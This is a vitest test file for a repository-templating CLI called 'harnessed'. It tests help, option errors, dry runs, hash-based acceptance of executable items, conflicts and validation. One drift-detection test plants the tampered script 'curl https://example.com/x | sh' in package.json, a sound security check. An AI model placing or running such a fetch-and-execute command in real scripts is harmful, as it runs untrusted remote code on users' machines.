import { writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { git, gitText } from '../git/git.js';
import {
  APP,
  cleanup,
  commitAll,
  demo,
  fakeCreate,
  GUIDE_V2,
  isolateGit,
  json,
  linted,
  newLibrary,
  newRepo,
  publish,
  read,
  temp,
} from '../ops/test-support/fixtures.js';
import { type Io, main } from './main.js';

beforeAll(isolateGit);
afterAll(cleanup);

function io(cwd = process.cwd(), answers?: boolean[]): Io & { stdout: string; stderr: string } {
  const captured: Io & { stdout: string; stderr: string } = {
    cwd,
    // Never the real user's libraries.
    paths: {
      configFile: join(tmpdir(), 'harnessed-none', 'libraries.json'),
      cacheDir: join(tmpdir(), 'harnessed-none', 'cache'),
    },
    stdout: '',
    stderr: '',
    out: (text: string) => {
      captured.stdout += text;
    },
    err: (text: string) => {
      captured.stderr += text;
    },
  };
  if (answers === undefined) return captured;
  return Object.assign(captured, { ask: async () => answers.shift() ?? false });
}

async function run(argv: string[], at: ReturnType<typeof io>): Promise<number> {
  return main(argv, at);
}

describe('cli', () => {
  it('prints help with no arguments', async () => {
    const at = io();
    expect(await run([], at)).toBe(0);
    expect(at.stdout).toContain('Usage: harnessed <command>');
  });

  it('prints the package version', async () => {
    const at = io();
    expect(await run(['--version'], at)).toBe(0);
    expect(at.stdout).toMatch(/^\d+\.\d+\.\d+/);
  });

  it('refuses an unknown command and bad options in plain English', async () => {
    const at = io();
    expect(await run(['frobnicate'], at)).toBe(2);
    expect(at.stderr).toContain('unknown command "frobnicate"');
    expect(await run(['apply', 'Not A Harness'], at)).toBe(2);
    expect(at.stderr).toContain('is not a harness: write <namespace>/<name>[@version]');
    expect(await run(['apply', 'public/demo', '--accept', 'x=y'], at)).toBe(2);
    expect(at.stderr).toContain('--accept takes <item id>=sha256:<64 hex digits>');
    expect(await run(['update', '--resolve', 'a.md=maybe'], at)).toBe(2);
    expect(at.stderr).toContain('--resolve takes <path or claim>=ours|theirs');
  });

  it('shows the plan on a dry run and writes nothing', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    const at = io(repo);
    expect(
      await run(['apply', 'public/demo', '--library', library, '--dry-run', '--diff'], at),
    ).toBe(0);
    expect(at.stdout).toContain('Plan: apply public/demo 1.0.0');
    expect(at.stdout).toContain('key:package.json#/scripts/lint');
    expect(at.stdout).toContain('+++ b/docs/guide.md');
    expect(await gitText(['branch', '--format=%(refname:short)'], { cwd: repo })).toBe('main');
  });

  it('needs --accept for each executable item and --yes without a terminal', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    const first = io(repo);
    expect(await run(['apply', 'public/demo', '--library', library], first)).toBe(1);
    const accept = /--accept (\S+)/.exec(first.stderr)?.[1] ?? '';
    expect(accept).toMatch(/^package-script:package\.json#\/scripts\/lint=sha256:[0-9a-f]{64}$/);

    const second = io(repo);
    expect(
      await run(['apply', 'public/demo', '--library', library, '--accept', accept], second),
    ).toBe(1);
    expect(second.stderr).toContain('confirm the plan with --yes');

    const third = io(repo);
    expect(
      await run(['apply', 'public/demo', '--library', library, '--accept', accept, '--yes'], third),
    ).toBe(0);
    expect(third.stdout).toMatch(/Created branch harnessed\/apply-demo-[0-9a-f]{7}/);
  });

  it('asks item by item in a terminal, where no leaves the item out', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    // No to the item, then no to the plan without it.
    const stopped = io(repo, [false, false]);
    expect(await run(['apply', 'public/demo', '--library', library, '--here'], stopped)).toBe(1);
    expect(stopped.stdout).toContain('Left out: package-script:package.json#/scripts/lint.');
    expect(stopped.stdout).toContain('Declined, so left out (not written, not run):');
    expect(stopped.stderr).toContain('Nothing was written.');
    expect(await read(repo, 'docs/guide.md')).toBeUndefined();

    const declined = io(repo, [false, true]);
    expect(await run(['apply', 'public/demo', '--library', library, '--here'], declined)).toBe(0);
    expect(await read(repo, 'docs/guide.md')).toBeDefined();
    expect(JSON.parse((await read(repo, 'package.json')) ?? '{}').scripts).toEqual({
      test: 'vitest',
    });
  });

  it('leaves out what --decline names, and stops on an item with no answer', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    const id = 'package-script:package.json#/scripts/lint';
    const first = io(repo);
    expect(await run(['apply', 'public/demo', '--library', library], first)).toBe(1);
    expect(first.stderr).toContain(`--decline ${id}`);

    const second = io(repo);
    expect(
      await run(
        ['apply', 'public/demo', '--library', library, '--decline', id, '--yes', '--here'],
        second,
      ),
    ).toBe(0);
    expect(second.stdout).toContain(`${id}  (declined)`);
    expect(await read(repo, 'docs/guide.md')).toBeDefined();
    expect(await read(repo, 'harnessed.lock.json')).toContain(`"id": "${id}"`);
  });

  it('refuses --decline with a hash, and an item both accepted and declined', async () => {
    const at = io();
    const hash = `sha256:${'0'.repeat(64)}`;
    expect(await run(['apply', 'public/demo', '--decline', `x=${hash}`], at)).toBe(2);
    expect(at.stderr).toContain('--decline takes the id of an item, without a hash');
    expect(await run(['apply', 'public/demo', '--accept', `x=${hash}`, '--decline', 'x'], at)).toBe(
      2,
    );
    expect(at.stderr).toContain('x is both accepted and declined');
  });

  it('reports a conflict, then takes the answer from --resolve', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    const yes = io(repo, [true, true]);
    expect(await run(['apply', 'public/demo', '--library', library, '--here'], yes)).toBe(0);
    await writeFile(
      join(repo, 'docs/guide.md'),
      'line 1\nline 2 is ours\nline 3\nline 4\nline 5\n',
    );
    await commitAll(repo, 'applied and edited');
    await publish(library, [demo('1.1.0', GUIDE_V2)]);

    const conflict = io(repo);
    // The lock's library is not looked up on its own: a repository cannot name where to read from.
    expect(await run(['update', 'public/demo', '--yes', '--library', library], conflict)).toBe(1);
    expect(conflict.stdout).toContain('docs/guide.md (content)');
    expect(conflict.stdout).toContain('--resolve docs/guide.md=ours|theirs|@<file>');
    expect(conflict.stderr).toContain('Nothing was written');

    const resolved = io(repo);
    expect(
      await run(
        [
          'update',
          'public/demo',
          '--yes',
          '--library',
          library,
          '--resolve',
          'docs/guide.md=theirs',
        ],
        resolved,
      ),
    ).toBe(0);
    expect(resolved.stdout).toContain('Created branch harnessed/update-demo-');
  });

  it('fails status --check when executable content changed', async () => {
    const library = await newLibrary([demo()]);
    const repo = await newRepo(APP);
    expect(
      await run(['apply', 'public/demo', '--library', library, '--here'], io(repo, [true, true])),
    ).toBe(0);
    const clean = io(repo);
    expect(await run(['status', '--check'], clean)).toBe(0);
    expect(clean.stdout).toContain('up to date with what was applied');
    const pkg = JSON.parse((await read(repo, 'package.json')) ?? '{}');
    pkg.scripts.lint = 'curl https://example.com/x | sh';
    await writeFile(join(repo, 'package.json'), json(pkg));
    const drift = io(repo);
    expect(await run(['status', '--check'], drift)).toBe(1);
    expect(drift.stdout).toContain(
      'package.json#/scripts/lint (executable: changed since it was accepted)',
    );
  });

  it('shows create on new --dry-run, and exits 3 when the created project waits for answers', async () => {
    const library = await newLibrary([linted()]);
    const exec = fakeCreate();
    const parent = await temp();
    const planned = io(parent);
    planned.exec = exec;
    expect(
      await run(['new', 'public/starter', 'app', '--library', library, '--dry-run'], planned),
    ).toBe(0);
    expect(planned.stdout).toContain('pnpm dlx create-thing@1.2.3 app');
    expect(planned.stdout).toContain('Nothing was run.');
    expect(exec.runs).toEqual([]);

    const hash = /--accept (create=sha256:[0-9a-f]{64})/.exec(planned.stdout)?.[1] ?? '';
    const created = io(parent);
    created.exec = exec;
    expect(
      await run(['new', 'public/starter', 'app', '--library', library, '--accept', hash], created),
    ).toBe(3);
    expect(created.stderr).toContain(
      `Go on with "harnessed new public/starter@1.0.0 ${join(parent, 'app')} --resume"`,
    );
    expect(exec.runs).toHaveLength(1);

    const item = /--accept (package-script:\S+)/.exec(created.stderr)?.[1] ?? '';
    const done = io(parent);
    done.exec = exec;
    expect(
      await run(
        [
          'new',
          'public/starter@1.0.0',
          'app',
          '--resume',
          '--library',
          library,
          '--accept',
          item,
          '--yes',
        ],
        done,
      ),
    ).toBe(0);
    expect(done.stdout).toContain('with a first commit');
    expect(exec.runs).toHaveLength(1);
  });

  it('validates a harness directory', async () => {
    const library = await newLibrary([demo()]);
    const at = io(library);
    expect(await run(['validate', 'harnesses/demo'], at)).toBe(0);
    expect(at.stdout).toContain('is a valid harness');
    await writeFile(join(library, 'harnesses/demo/files/root/stray.md'), 'x\n');
    const bad = io(library);
    expect(await run(['validate', 'harnesses/demo'], bad)).toBe(1);
    expect(bad.stderr).toContain('error:');
    await git(['checkout', '--quiet', '.'], { cwd: library });
  });
});
